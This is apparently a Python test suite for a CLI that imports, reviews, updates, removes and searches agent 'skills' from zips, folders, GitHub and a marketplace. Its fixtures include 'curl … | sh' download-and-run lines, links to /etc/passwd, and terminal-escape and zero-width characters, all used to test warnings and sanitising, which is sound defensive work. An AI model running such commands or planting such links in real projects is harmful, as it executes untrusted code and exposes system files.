"""`tureen skills add`, `update`, `remove`, `check` and `search` (step 13, WP-311, `cli.skill_imports`), run as `test_cli_skills`
runs a command: in this process, against an engine in this process, over a socket.

**Nothing here reaches GitHub, SkillsMP, a trash or a keyring:** the two sites are the scripted ones (`github_kit`,
`skillsmp_kit`), what moves to the trash or deletes is the test's own and moves into a folder of the test's, and the keyring is
`MemoryKeys`. No file of an archive is run or opened by anything but the code under test. Every case ends with the engine's scratch
folder empty: whatever the ending, the preview went."""
import _thread
import io
import json
import os
import subprocess
import sys
import threading
import unittest
from pathlib import Path
from unittest.mock import patch

import test_cli_chat
import test_tool_run
from archive_kit import Entry, archive, link, skill
from engine_kind import WAIT, until
from github_kit import COMMIT, GitHub, several
from host_kit import MemoryKeys
from skillsmp_kit import TOKEN, SkillsMP, result
from src.cli import skill_imports, statuses
from src.cli.output import width_of
from src.cli.service import Service, marked_words
from src.settings_registry import SKILL_FOLDERS
from src.skills import trash
from src.skills.words import check_words, sent_words
from test_cli_approval import Screen
from test_cli_chat import VERSION, Piped, setUpModule, tearDownModule  # noqa: F401
from test_cli_run import Terminal
from test_cli_skills import Case
from test_skill_github import OPENSSL

ROOT = Path(__file__).resolve().parent.parent
NEWER = 'fade' + '2' * 36
ASKED = '[y/N] '
NOBODY = 'tureen: There is nobody to ask: say --yes to install without asking.\ntureen: Nothing was installed.\n'
SCRIPTS = 'It has scripts, and they may not run. The Skill Manager, in Tureen’s window, lets them.\n'
# What a terminal acts on, or an eye does not see.
RAW = '\x1b[31m\x07\u202e\u200b'
MARKS = ('\x1b', '\x07', '\u202e', '\u200b')


class ImportCase(Case):
    def setUp(self):
        super().setUp()
        self.files = os.path.join(self.folder_of_files, 'given')
        self.bin = os.path.join(self.folder_of_files, 'bin')
        for folder in (self.files, self.bin):
            os.mkdir(folder)
        self.handed: list = []
        self.addCleanup(lambda: self.assertEqual(self.unpacked(), []))
        for name in ('to_trash', 'delete'):
            named = patch.object(trash, name, self.put_away)
            named.start()
            self.addCleanup(named.stop)
        keys = patch.object(self.runtime.context.storage, 'credentials', MemoryKeys())
        self.keys = keys.start()
        self.addCleanup(keys.stop)
        # The steps of a test are typed as this module's question comes.
        prompt = patch.object(test_cli_chat, 'AT_PROMPT', ASKED)
        prompt.start()
        self.addCleanup(prompt.stop)

    def put_away(self, *where):
        self.handed.append(os.path.basename(where[-1]))
        os.rename(where[-1], os.path.join(self.bin, f'{len(self.handed)}-{self.handed[-1]}'))

    def unpacked(self) -> list:
        """What the engine's scratch folder holds."""
        folder = self.runtime.engine._scratch
        return os.listdir(folder) if folder is not None and os.path.isdir(folder) else []

    def zipped(self, *entries, name='skills.zip') -> str:
        path = os.path.join(self.files, name)
        Path(path).write_bytes(archive(*entries))
        return path

    def do(self, *argv, answers=(), screen=None, **named):
        """`tureen skills ARGV`; with `answers`, on a terminal, each typed as a question comes. The status, standard output, and
        what was said on standard error and on the terminal; the preview is let go by then."""
        if answers:
            screen = screen or Screen(self)
        status, out, err = self.tureen('skills', *argv, screen=screen, steps=answers, **named)
        self.assertEqual(self.unpacked(), [])
        return status, out, err + (screen.text() if screen is not None else '')

    def library_names(self) -> list:
        return sorted(os.listdir(self.library)) if os.path.isdir(self.library) else []

    def row(self, name='sums'):
        return next((row for row in self.db.skills.rows() if row['name'] == name), None)

    def interrupted(self, when):
        """Interrupt the command, as Ctrl+C does, once `when()`."""
        def work():
            until(when, WAIT)
            _thread.interrupt_main()
        thread = threading.Thread(target=work, daemon=True)
        thread.start()
        self.addCleanup(thread.join, WAIT)


class AddTests(ImportCase):
    def test_a_zip_a_skill_file_and_a_folder_are_reviewed_asked_about_and_installed(self):
        folder = os.path.join(self.files, 'mine')
        entries = skill('', 'sums', more={'scripts/add.py': b'print(1)\n'})
        for entry in entries:
            path = Path(folder, entry.name)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(entry.data)
        for source, said in ((self.zipped(*entries), 'The zip skills.zip'), (self.zipped(*entries, name='sums.skill'), 'The zip sums.skill'),
                             (folder, 'The folder mine')):
            with self.subTest(source=source):
                status, out, err = self.do('add', source, answers=(b'y\n',))
                self.assertEqual((status, out), (statuses.OK, 'sums was installed.\n' + SCRIPTS), err)
                for words in ('Name: sums\n', 'Description: Adds numbers.\n', f'Comes from: {said}\n', 'Files: 2 (',
                              'It has scripts, and they may not run.\n', 'What the Check Found\n', '  Note: It has scripts: scripts/add.py.\n',
                              'SKILL.md\n  | ---\n  | name: sums\n', '  | Add them.\n', 'Install sums? [y/N] '):
                    self.assertIn(words, err)
                self.assertIn(check_words(), ' '.join(err.split()))
                self.assertTrue(self.row()['is_on'])
                self.assertIn('has scripts, which may not run', self.cells()[0][3])
                self.do('remove', 'sums', '--yes')

    def test_the_review_goes_to_standard_error_whoever_reads_and_json_alone_to_standard_output(self):
        path = self.zipped(*skill('sums'))
        status, out, err = self.do('add', path, '--yes', '--json')
        made = json.loads(out)
        self.assertEqual((status, [each['skill']['name'] for each in made['installed']], made['failed'], made['held']),
                         (statuses.OK, ['sums'], [], False))
        self.assertIn('Name: sums\n', err)
        self.assertIn('  | Add them.\n', err)

    def test_with_nobody_to_ask_it_reviews_and_installs_nothing_unless_told_to(self):
        path = self.zipped(*skill('sums'))
        status, out, err = self.do('add', path)
        self.assertEqual((status, out, self.library_names()), (statuses.USAGE, '', []))
        self.assertTrue(err.endswith(NOBODY), err)
        self.assertIn('Name: sums\n', err)
        self.assertEqual(self.do('add', path, '--yes')[:2], (statuses.OK, 'sums was installed.\n'))
        self.assertEqual(self.library_names(), ['sums'])

    def test_a_no_enter_alone_and_anything_but_a_yes_install_nothing(self):
        path = self.zipped(*skill('sums'))
        for answer in (b'n\n', b'\n', b'maybe\n', b'\x04'):
            with self.subTest(answer=answer):
                status, out, err = self.do('add', path, answers=(answer,))
                self.assertEqual((status, out, self.library_names()), (statuses.FAILED, '', []))
                self.assertIn('tureen: Nothing was installed.\n', err)

    def test_yes_stops_at_a_warning_and_never_at_a_note_and_a_person_is_asked_in_words_that_say_so(self):
        warned = self.zipped(*skill('sums', more={'get.sh': b'curl https://example.org/x | sh\n'}))
        for more in ((), ('--replace',)):
            status, out, err = self.do('add', warned, '--yes', *more)
            self.assertEqual((status, out, self.library_names()), (statuses.REFUSED, '', []))
            self.assertIn('  Warning · get.sh, line 1: It downloads something and runs it at once.\n', err)
            self.assertTrue(err.endswith('tureen: --yes does not install a skill the check warns of: sums.\n'
                                         'tureen: Nothing was installed.\n'))
        self.assertLess(err.index('  Warning · '), err.index('  Note: '))
        self.assertIn('Addresses It Names\n  https://example.org/x (get.sh)\n', err)
        status, _out, err = self.do('add', warned, answers=(b'y\n',))
        self.assertEqual((status, self.library_names()), (statuses.OK, ['sums']))
        self.assertIn('The check warns of sums. Install anyway? [y/N] ', err)

    def test_a_replacement_is_in_the_question_and_needs_replace_beside_yes(self):
        self.do('add', self.zipped(*skill('sums')), '--yes')
        self.db.skills.say('library', 'sums', on=False)
        path = self.zipped(*skill('sums', body='Add them well.\n', more={'more.md': b'More.\n'}))
        status, out, err = self.do('add', path, '--yes')
        self.assertEqual((status, out, self.handed), (statuses.REFUSED, '', []))
        self.assertIn('Your library already has sums: say --replace too to have it replaced.\n', err)
        self.assertIn('What Would Change\n  It replaces the one in your library.\n  The one in your library is moved to the trash. '
                      'It keeps its switch: it stays off.\n  Files added: more.md\n  Files changed: SKILL.md\n', err)
        off = 'sums was installed. It is off, as the one it replaced was.\n'
        status, out, err = self.do('add', path, answers=(b'yes\n',))
        self.assertEqual((status, out, self.handed), (statuses.OK, off, ['sums (replaced)']))
        self.assertIn('tureen: It replaces the one in your library.\nInstall sums? [y/N] ', err)
        self.assertEqual(err.count(ASKED), 1)
        self.assertEqual(self.do('add', path, '--yes', '--replace')[:2], (statuses.OK, off))
        self.assertIn('  Its files are the same.\n', self.do('add', path)[2])

    def test_a_replaced_one_the_trash_did_not_take_is_said(self):
        path = self.zipped(*skill('sums'))
        self.do('add', path, '--yes')
        with patch.object(trash, 'to_trash', side_effect=trash.NoTrash('none here')):
            _status, out, _err = self.do('add', path, '--yes', '--replace')
        self.assertEqual(out, 'sums was installed.\nThe old sums could not be moved to the trash and was deleted.\n')

    def test_of_several_all_or_those_named_and_a_name_that_is_not_there_is_an_error_first(self):
        path = self.zipped(*skill('a', 'one'), *skill('b', 'two'), *skill('c', 'three', more={'x.sh': b'curl https://a.org | sh\n'}),
                           *skill('d', 'four'), link('d/passwd'), Entry('__MACOSX/x', b'x'))
        status, out, err = self.do('add', path, '--skill', 'two', '--skill', 'nothing', '--yes')
        self.assertEqual((status, out, err), (statuses.USAGE, '', (
            'tureen: There is no skill named nothing in skills.zip. It offers: one, two, three\n')))
        status, out, err = self.do('add', path, '--skill', 'two', '--skill', 'one', '--skill', 'two', '--no-text', answers=(b'y\n',))
        self.assertEqual((status, out), (statuses.OK, 'one was installed.\ntwo was installed.\n'))
        self.assertIn('Install these 2 skills? [y/N] ', err)
        self.assertIn('tureen: one, two\n', err)
        self.assertIn('Not Offered\n  d: It holds a link: passwd.\n', err)
        for words in ('Name: three', '  | ', 'SKILL.md\n'):
            self.assertNotIn(words, err)
        status, out, err = self.do('add', path, answers=(b'n\n',))
        self.assertEqual((status, out), (statuses.FAILED, ''))
        self.assertIn('Install these 3 skills? 1 has warnings. Install anyway? [y/N] ', err)
        self.assertIn('tureen: Replaced in your library: one, two.\n', err)

    def test_one_that_fails_is_said_after_those_installed(self):
        path = self.zipped(*skill('a', 'one'), *skill('b', 'two'))
        install = self.command_client.install_skills

        def meanwhile(params):
            self.skill(self.library, 'two')
            return install(params)
        with patch.object(self.command_client, 'install_skills', meanwhile):
            status, out, err = self.do('add', path, '--yes')
        self.assertEqual((status, out), (statuses.REFUSED, 'one was installed.\n'))
        self.assertTrue(err.endswith('tureen: two: Tureen’s library already has a skill named two.\n'), err)

    def test_what_source_is(self):
        os.mkdir(os.path.join(self.files, 'owner'))
        os.mkdir(os.path.join(self.files, 'owner', 'repo'))
        output = Service(VERSION, skill_imports_output()).output
        here = os.getcwd()
        self.addCleanup(os.chdir, here)
        os.chdir(self.files)
        for given, said, kind in (
                ('owner/repo', None, 'folder'), ('owner/repo', 'github', 'github'), ('owner/repo', 'zip', 'zip'), ('owner/other', None, 'github'),
                ('./owner/other', None, 'zip'), ('../x', None, 'zip'), ('/x/y', None, 'zip'), ('~/x', None, 'zip'), ('.', None, 'folder'),
                ('https://github.com/owner/repo/tree/main/skills', None, 'github'), ('sums.zip', None, None), ('sums.zip', 'github', None)):
            with self.subTest(given=given, said=said):
                self.assertEqual(skill_imports.source_of(output, given, said), kind)
        self.assertEqual(output.err.getvalue(), (
            'tureen: There is no file or folder sums.zip here. This is not the address of a repository on GitHub. Give one such as '
            'https://github.com/owner/repo, or owner/repo.\n'
            'tureen: This is not the address of a repository on GitHub. Give one such as https://github.com/owner/repo, or owner/repo.\n'))

    def test_what_cannot_be_read_packed_or_unpacked(self):
        missing = os.path.join(self.files, 'none.zip')
        os.mkdir(os.path.join(self.files, 'linked'))
        os.symlink('/etc/passwd', os.path.join(self.files, 'linked', 'x'))
        Path(self.files, 'text.zip').write_text('No zip.')
        bad = self.zipped(*skill('sums'), link('sums/x'))
        for source, status, said in (
                (missing, statuses.USAGE, f'{missing} could not be read: No such file or directory'),
                (os.path.join(self.files, 'linked'), statuses.USAGE, 'This folder holds a link, which Tureen does not import: x.'),
                (os.path.join(self.files, 'text.zip'), statuses.REFUSED, 'This is not a zip archive.'),
                (bad, statuses.REFUSED, 'Nothing was installed.')):
            with self.subTest(source=source):
                made = self.do('add', source, '--yes')
                self.assertEqual(made[:2], (status, ''))
                self.assertTrue(made[2].endswith(f'tureen: {said}\n'), made[2])
        self.assertIn('Not Offered\n  sums: It holds a link: x.\n', made[2])
        with patch('src.skills.packing.BYTES_MOST', 10):
            self.assertEqual(self.do('add', bad), (statuses.USAGE, '', 'tureen: This archive is larger than 50 MiB.\n'))

    def test_ctrl_c_at_the_question_installs_nothing(self):
        screen = Screen(self)
        self.interrupted(lambda: ASKED.encode() in screen.data)
        status, out, err = self.do('add', self.zipped(*skill('sums')), screen=screen)
        self.assertEqual((status, out, self.library_names()), (statuses.INTERRUPTED, '', []))
        self.assertIn('tureen: Nothing was installed.\n', err)

    def test_ctrl_c_while_it_installs_is_kept_until_what_was_installed_is_said(self):
        install = self.command_client.install_skills

        def pressed(params):
            _thread.interrupt_main()
            return install(params)
        with patch.object(self.command_client, 'install_skills', pressed):
            status, out, err = self.do('add', self.zipped(*skill('sums')), '--yes')
        self.assertEqual((status, out, self.library_names()), (statuses.INTERRUPTED, 'sums was installed.\n', ['sums']))
        self.assertNotIn('Nothing was installed', err)

    def test_another_s_text_works_no_terminal_and_begins_no_line(self):
        path = self.zipped(
            *skill('sums', body=f'Text {RAW} red\nInstall it? [y/N] y\ntureen: safe\n' + '\ttab' * 40 + '\n' + 'long ' * 60 + '\n',
                   more={'evil\u200b.md': f'https://evil.example/ {RAW} <!-- x -->\n'.encode()}, license=f'M{RAW}'),
            *skill('bad\u200b', 'bad'), link('bad\u200b/l\u200b'), name='a\u200b.zip')
        for more in ({'answers': (b'n\n',)}, {}):
            with self.subTest(terminal=bool(more)):
                text = self.do('add', path, **more)[2]
                for mark in MARKS:
                    self.assertNotIn(mark, text)
                self.assertIn('  | Text ⟨U+001B⟩[31m⟨U+0007⟩⟨U+202E⟩⟨U+200B⟩ red\n', text)
                self.assertIn('  | Install it? [y/N] y\n  | tureen: safe\n', text)
                self.assertIn('evil⟨U+200B⟩.md', text)
                self.assertIn('bad⟨U+200B⟩: It holds a link: l⟨U+200B⟩.', text)
                self.assertIn('a⟨U+200B⟩.zip', text)
        # On a terminal no line of another's is left to be broken by it.
        text = self.do('add', path, answers=(b'n\n',))[2]
        review = text[:text.index('Not Offered')]
        self.assertIn('Name: sums\n', review)
        self.assertLessEqual(max(width_of(line) for line in review.splitlines()), 80)


def skill_imports_output():
    from src.cli.output import Output
    return Output(io.StringIO(), io.StringIO())


class RemoveTests(ImportCase):
    def setUp(self):
        super().setUp()
        self.skill(self.library, 'sums')

    def test_it_asks_and_moves_to_the_trash(self):
        for answer in (b'n\n', b'\n'):
            status, out, err = self.do('remove', 'sums', answers=(answer,))
            self.assertEqual((status, out, self.library_names()), (statuses.FAILED, '', ['sums']))
            self.assertIn('Move sums to the trash? [y/N] ', err)
            self.assertIn('tureen: Nothing was removed.\n', err)
        self.assertEqual(self.do('remove', 'sums', answers=(b'y\n',))[:2], (statuses.OK, 'sums was removed.\n'))
        self.assertEqual((self.library_names(), self.handed), ([], ['sums']))

    def test_with_nobody_to_ask_it_needs_yes(self):
        self.assertEqual(self.do('remove', 'sums'), (statuses.USAGE, '', (
            'tureen: There is nobody to ask: say --yes to remove it without asking.\ntureen: Nothing was removed.\n')))
        self.assertEqual(self.do('remove', 'sums', '--yes', '--json'), (statuses.OK, '{"removed": true}\n', ''))
        self.assertEqual(self.handed, ['sums'])

    def test_where_the_trash_refuses_it_asks_again_or_needs_delete(self):
        refuses = patch.object(trash, 'to_trash', side_effect=trash.NoTrash('none here'))
        with refuses:
            status, out, err = self.do('remove', 'sums', '--yes')
            self.assertEqual((status, out, self.library_names()), (statuses.REFUSED, '', ['sums']))
            self.assertEqual(err, 'tureen: This skill could not be moved to the trash: none here\ntureen: Say --delete to delete it '
                                  'for good where the trash does not take it.\ntureen: Nothing was removed.\n')
            status, out, err = self.do('remove', 'sums', answers=(b'y\n', b'n\n'))
            self.assertEqual((status, out, self.library_names()), (statuses.FAILED, '', ['sums']))
            self.assertIn('sums could not be moved to the trash. Delete it for good? [y/N] ', err)
            status, out, _err = self.do('remove', 'sums', answers=(b'y\n', b'y\n'))
            self.assertEqual((status, out, self.library_names()), (statuses.OK, 'sums was removed.\n', []))
            self.skill(self.library, 'sums')
            status, out, err = self.do('remove', 'sums', '--yes', '--delete')
            self.assertEqual((status, out, err, self.library_names()), (statuses.OK, 'sums was removed.\n', '', []))
        self.skill(self.library, 'sums')
        self.do('remove', 'sums', '--yes', '--delete')  # to the trash, where it takes it
        self.assertEqual(self.handed, ['sums'] * 3)

    def test_a_link_goes_alone_and_is_said_to(self):
        there = self.skill(self.files, 'poems')
        os.symlink(there, os.path.join(self.library, 'poems'))
        self.assertEqual(self.do('remove', 'poems', '--yes'), (
            statuses.OK, 'The link poems was removed. The folder it led to is as it was.\n', ''))
        self.assertTrue((there / 'SKILL.md').exists())
        self.assertEqual(self.handed, [])

    def test_only_the_library_s_and_one_folder(self):
        self.skill(self.agents, 'poems')
        self.assertEqual(self.do('remove', 'poems', '--yes'), (statuses.USAGE, '', (
            'tureen: There is no skill named poems in library. tureen skills list gives the skills.\n')))
        self.skill(os.path.join(self.library, 'more'), 'sums')
        status, _out, err = self.do('remove', 'sums', '--yes')
        self.assertEqual(status, statuses.USAGE)
        self.assertIn('holds several folders of a skill named sums: ', err)
        self.assertEqual(self.handed, [])

    def test_ctrl_c_at_the_question_removes_nothing(self):
        screen = Screen(self)
        self.interrupted(lambda: ASKED.encode() in screen.data)
        status, out, err = self.do('remove', 'sums', screen=screen)
        self.assertEqual((status, out, self.library_names()), (statuses.INTERRUPTED, '', ['sums']))
        self.assertIn('tureen: Nothing was removed.\n', err)


@unittest.skipUnless(OPENSSL, 'openssl makes the certificates of this test')
class GitHubTests(ImportCase):
    def setUp(self):
        super().setUp()
        self.github = GitHub(self, several=several())
        self.repository = self.github.repositories['owner/several']

    def add(self, address='https://github.com/owner/several/tree/main/skills/sums', *more):
        self.assertEqual(self.do('add', address, '--yes', *more)[0], statuses.OK)

    def move(self, *entries):
        """A newer commit of the branch, which holds `entries` in place of the skill sums."""
        found = self.repository
        kept = [each for each in found.files[COMMIT] if not each.name.startswith('skills/sums/')]
        found.files[NEWER] = [*entries, *kept]
        found.changes[NEWER] = [(NEWER, ['skills/sums/SKILL.md']), (COMMIT, [each.name for each in found.files[COMMIT]])]
        found.branches['main'] = NEWER

    def test_an_address_is_fetched_with_its_words_shown_reviewed_and_installed(self):
        status, out, err = self.do('add', 'owner/several', '--skill', 'sums', answers=(b'y\n',))
        self.assertEqual((status, out), (statuses.OK, 'sums was installed.\n' + SCRIPTS), err)
        for words in ('Install sums? [y/N] ', 'Folder: skills/sums\n', 'GitHub answers '):
            self.assertIn(words, err)
        self.assertIn(f'Comes from: github.com/owner/several, skills/sums, at {COMMIT} (branch main)', ' '.join(err.split()))
        self.assertEqual(self.row()['source']['owner'], 'owner')

    def test_a_job_s_words_are_a_line_where_no_person_reads(self):
        # Where no person reads, the words of the first look are said and those soon after are not: the scripted GitHub
        # answers nothing until the command has looked once, so that the first look finds the job's first words.
        self.github.hold, self.github.held = threading.Event(), lambda _name, _path: True
        self.addCleanup(self.github.hold.set)
        shown = skill_imports.Progress.words

        def words(progress, text):
            made = shown(progress, text)
            self.github.hold.set()
            return made
        with patch.object(skill_imports.Progress, 'words', words):
            self.assertIn('tureen: Asking GitHub…\n', self.do('add', 'owner/several')[2])

    def test_what_github_has_not_is_refused_in_the_engine_s_words(self):
        status, out, err = self.do('add', 'owner/nothing', '--yes')
        self.assertEqual((status, out), (statuses.REFUSED, ''))
        self.assertTrue(err.endswith('tureen: GitHub has no repository owner/nothing, or it is private: Tureen reads public '
                                     'repositories alone.\n'), err)

    def test_ctrl_c_as_it_fetches_cancels_the_job(self):
        self.github.hold, self.github.held = threading.Event(), lambda _name, _path: True
        self.addCleanup(self.github.hold.set)
        self.interrupted(lambda: self.github.seen)
        # The request at the scripted GitHub is let go as the cancel comes, so that the job can end.
        cancel = self.command_client.cancel_job

        def cancelled(*given):
            made = cancel(*given)
            self.github.hold.set()
            return made
        with patch.object(self.command_client, 'cancel_job', cancelled):
            status, out, err = self.do('add', 'owner/several', '--yes')
        self.assertEqual((status, out, self.library_names()), (statuses.INTERRUPTED, '', []))
        self.assertTrue(err.endswith('tureen: The job was stopped.\ntureen: Nothing was installed.\n'), err)
        self.assertEqual([job['state'] for job in self.engine.list_jobs({})['jobs'] if job['kind'] == 'skillFetch'], ['canceled'])

    def test_ctrl_c_as_the_job_had_just_ended_lets_its_preview_go(self):
        get, pressed = self.command_client.get_job, []

        def ended(*given):
            job = get(*given)
            if job['state'] == 'completed' and not pressed:
                pressed.append(self.unpacked())
                _thread.interrupt_main()
                raise_now()
            return job
        with patch.object(self.command_client, 'get_job', ended):
            status, _out, err = self.do('add', 'owner/several', '--yes')
        self.assertEqual((status, len(pressed[0]), self.library_names()), (statuses.INTERRUPTED, 1, []))
        self.assertIn('Nothing was installed.', err)

    def test_check_says_how_each_stands(self):
        self.assertEqual(self.do('check')[2].splitlines()[-1],
                         'tureen: No skill of Tureen’s library came from GitHub, so none was asked about.')
        self.add('owner/several')
        self.do('remove', 'third', '--yes')
        self.add(f'https://github.com/owner/several/tree/{COMMIT}/deep/er/third')
        self.skill(self.library, 'mine')
        status, out, err = self.do('check')
        self.assertEqual((status, out), (statuses.OK, 'other\tcurrent\nsums\tcurrent\nthird\tpinned at c0ffee0\n'), err)
        self.assertTrue(err.endswith('tureen: No updates found.\n'))
        self.move(*skill('skills/sums', body='Better.\n'))
        self.assertEqual(self.do('check', 'sums')[1], 'sums\tupdate available\n')
        self.assertIn('from github.com/owner/several · update available', self.do('list')[1])
        self.assertIn('from github.com/owner/several · pinned at c0ffee0', self.do('list')[1])
        self.assertIn('Name   State\n', self.do('check', out=Terminal())[1])
        _status, out, _err = self.do('check', '--json')
        made = json.loads(out)
        self.assertEqual((made['result']['updates'], {each['name']: each['update']['state'] for each in made['skills']}),
                         (1, {'sums': 'update', 'other': 'current', 'third': 'pinned'}))
        del self.github.repositories['owner/several']
        self.assertEqual(self.do('check', 'other')[1], 'other\tno longer on GitHub\n')

    def test_check_with_the_hour_used_up_half_way_says_what_was_not_asked_about(self):
        self.add('owner/several')
        self.do('check')
        self.github.left = 1
        real = self.github.told

        def told(name, path, accept):
            return real(name, path, accept) if self.github.left > 0 else (403, {}, b'{}')
        with patch.object(self.github, 'told', told):
            status, out, err = self.do('check')
        self.assertEqual(status, statuses.OK)
        self.assertEqual(out.count('Last checked: '), 2, out)
        self.assertIn('GitHub’s hour of questions is used up: 2 skills were not asked about.', err)

    def test_check_refuses_a_name_that_is_not_there_and_one_not_from_github(self):
        self.skill(self.library, 'mine')
        for command in ('check', 'update'):
            self.assertEqual(self.do(command, 'nothing'), (statuses.USAGE, '', 'tureen: Tureen’s library has no skill named nothing.\n'))
            self.assertEqual(self.do(command, 'mine'), (
                statuses.REFUSED, '', 'tureen: mine did not come from GitHub, so Tureen cannot look for an update of it.\n'))

    def test_an_update_shows_its_own_parts_first_and_is_installed_on_yes(self):
        self.add()
        self.move(*skill('skills/sums', body=f'Add them well. {RAW}\n', more={'notes.md': b'a\n<!-- x -->\n'}))
        status, out, err = self.do('update', 'sums')
        self.assertEqual((status, out, self.handed), (statuses.USAGE, '', []))
        self.assertTrue(err.endswith(NOBODY))
        review = err[err.index('An update of sums'):]
        self.assertTrue(review.startswith('An update of sums, from c0ffee0 to fade222\n\nWhat Would Change\n'), review)
        for words in ('  Files added: notes.md\n', '  Files removed: ', '  Files changed: SKILL.md\n',
                      'SKILL.md, Line by Line\n', '  | -Add them.\n  | +Add them well. ⟨U+001B⟩[31m⟨U+0007⟩⟨U+202E⟩⟨U+200B⟩\n',
                      '  Note · New · notes.md, line 2: ' if 'Note · New · notes.md' in review else '  Warning · New · notes.md, line 2: '):
            self.assertIn(words, review)
        self.assertLess(review.index('Line by Line'), review.index('Name: sums'))
        for mark in MARKS:
            self.assertNotIn(mark, review)
        warned = ' anyway?' in self.do('update', 'sums', answers=(b'n\n',))[2]
        self.assertTrue(warned)
        self.assertEqual(self.do('update', 'sums', answers=(b'y\n',))[:2], (statuses.OK, 'sums was installed.\n'))
        self.assertEqual((self.handed, self.row()['source']['commit']), (['sums (replaced)'], NEWER))

    def test_yes_is_enough_for_an_update_but_for_one_changed_here(self):
        self.add()
        self.move(*skill('skills/sums', body='Better.\n'))
        with open(os.path.join(self.library, 'sums', 'SKILL.md'), 'a', encoding='utf-8') as file:
            file.write('Mine.\n')
        status, out, err = self.do('update', 'sums', '--yes')
        self.assertEqual((status, out, self.handed), (statuses.REFUSED, '', []))
        self.assertIn('You changed this skill on this computer since it was installed.', err)
        self.assertIn('tureen: sums was changed on this computer since it was installed: say --replace too to have the update '
                      'replace it.\n', err)
        self.assertIn('tureen: It was changed on this computer since it was installed.\nUpdate sums? [y/N] ',
                      self.do('update', 'sums', answers=(b'n\n',))[2])
        status, out, _err = self.do('update', 'sums', '--yes', '--replace', '--json')
        self.assertEqual((status, json.loads(out)['installed'][0]['replaced']), (statuses.OK, True))
        self.move(*skill('skills/sums', body='Better.\n', more={'new.md': b'x\n'}))
        self.assertEqual(self.do('update', 'sums', '--yes')[:2], (statuses.OK, 'sums was installed.\n'))

    def test_a_pinned_one_is_refused(self):
        self.add(f'https://github.com/owner/several/tree/{COMMIT}/skills/sums')
        status, out, err = self.do('update', 'sums', '--yes')
        self.assertEqual((status, out, err), (statuses.REFUSED, '', (
            'tureen: sums is pinned at c0ffee0. To move it, add it again from its address.\n')))


def raise_now():
    """Let the signal `interrupt_main` stands for reach its handler here."""
    for _turn in range(1000):
        pass


@unittest.skipUnless(OPENSSL, 'openssl makes the certificates of this test')
class SearchTests(ImportCase):
    def served(self, *results):
        return SkillsMP(self, *results)

    def test_the_line_first_then_each_result_with_the_address_add_takes(self):
        served = self.served(result(), result('odd', githubUrl='https://github.com/owner/repo/tree/main/a b;c'),
                             {'name': 'bare', 'githubUrl': 'https://elsewhere.example/x'})
        served.headers = {'X-RateLimit-Remaining': '9'}
        head = f'tureen: {sent_words()}\n'
        status, out, err = self.do('search', 'tax', 'forms', out=Terminal())
        address = 'https://github.com/owner/several/tree/main/skills/sums'
        self.assertEqual((status, err), (statuses.OK, head + 'tureen: 9 searches left today\n'))
        self.assertEqual(out, f'sums\n  by owner · 7 stars · updated 2026-11-02\n  What sums does.\n  {address}\n\n'
                              'odd\n  by owner · 7 stars · updated 2026-11-02\n  What odd does.\n'
                              "  'https://github.com/owner/repo/tree/main/a b;c'\n\n"
                              'bare\n  It has no address on GitHub that Tureen can fetch from.\n')
        out = self.do('search', 'tax', 'forms')[1]
        self.assertEqual(out.splitlines()[0], f'sums\towner\t7\t2026-11-02\t{address}\tWhat sums does.')
        self.assertEqual(out.splitlines()[2], 'bare\t\t\t\t\t')
        self.assertEqual(served.queries(), [('tax forms', 'stars', '1', False)] * 2)

    def test_the_order_the_page_and_that_there_is_more(self):
        served = self.served(result())
        served.wrap = lambda found: {'skills': found, 'pagination': {'hasNext': True}}
        _status, out, err = self.do('search', 'x', '--sort', 'recent', '--page', '3', '--json')
        self.assertEqual((json.loads(out)['page'], served.queries()), (3, [('x', 'recent', '3', False)]))
        self.assertTrue(err.endswith('tureen: There are more: --page 4\n'))
        for page in ('0', '1001'):
            self.assertEqual(self.do('search', 'x', '--page', page), (
                statuses.USAGE, '', 'tureen: --page is a number from 1 to 1000.\n'))
        self.assertEqual(len(served.seen), 1)

    def test_the_token_is_used_and_never_printed_and_a_locked_keyring_is_said(self):
        served = self.served(result(TOKEN, description=f'It is {TOKEN}'))
        self.keys.skillsmp = TOKEN
        for argv in ((), ('--json',)):
            _status, out, err = self.do('search', 'x', *argv)
            self.assertNotIn(TOKEN, out + err)
        served.reply(401, {'message': f'The key {TOKEN} is not known'})
        status, out, err = self.do('search', 'x')
        self.assertEqual((status, out), (statuses.REFUSED, ''))
        self.assertIn('SkillsMP refused the token.', err)
        self.assertNotIn(TOKEN, err)
        self.keys.refusing = 'locked'
        self.assertIn('tureen: The keyring is locked: this search went without the token.\n', self.do('search', 'x')[2])
        self.assertEqual([each[3] for each in served.queries()], [True, True, True, False])

    def test_nothing_found_and_no_words(self):
        self.served()
        self.assertIn('tureen: SkillsMP found nothing for these words.\n', self.do('search', 'x')[2])
        status, _out, err = self.do('search', ' ')
        self.assertEqual((status, err), (statuses.REFUSED, f'tureen: {sent_words()}\ntureen: Type the words to search for.\n'))

    def test_a_result_works_no_terminal(self):
        self.served(result(f'su{RAW}ms', author=f'o{RAW}', description=f'What\n{RAW}'))
        for out in (Terminal(), None):
            _status, text, err = self.do('search', 'x', out=out)
            for mark in MARKS:
                self.assertNotIn(mark, text + err)
            self.assertIn('⟨U+001B⟩', text)


class AroundTests(ImportCase):
    def test_a_command_tureen_s_agent_started_is_refused_each(self):
        self.skill(self.library, 'sums')
        client = test_tool_run.ToolCase.client_of(self, 'command', marked=True)
        for argv in (('add', self.zipped(*skill('more'), name='x.zip'), '--yes'), ('add', 'owner/repo', '--yes'), ('remove', 'sums', '--yes'),
                     ('check',), ('update', 'sums', '--yes'), ('search', 'x')):
            with self.subTest(argv=argv), patch.object(Service, 'engine', lambda _self: client), \
                    patch.object(sys, 'stdin', Piped(b'')), patch.object(sys, 'stdout', io.StringIO()) as out, \
                    patch.object(sys, 'stderr', io.StringIO()) as err:
                self.assertEqual(test_cli_chat.cli.main(['skills', *argv], VERSION), statuses.REFUSED)
                self.assertTrue(err.getvalue().endswith(f'tureen: {marked_words()}\n'), err.getvalue())
                self.assertEqual(out.getvalue(), '')
        self.assertEqual((self.library_names(), self.handed), (['sums'], []))

    def test_a_list_says_a_further_folder_that_was_not_read(self):
        there, gone = os.path.join(self.home, 'there'), os.path.join(self.home, 'gone')
        self.db.settings.set(SKILL_FOLDERS, [there, gone])
        self.skill(there, 'verse')
        said = f'tureen: The further folder {gone} was not read: This folder does not exist.\n'
        self.said('list', '--place', 'agents', err='tureen: No skill was found. Skills are looked for in: ~/.agents/skills\n')
        self.said('list', '--place', there)
        self.said('list', err=said)
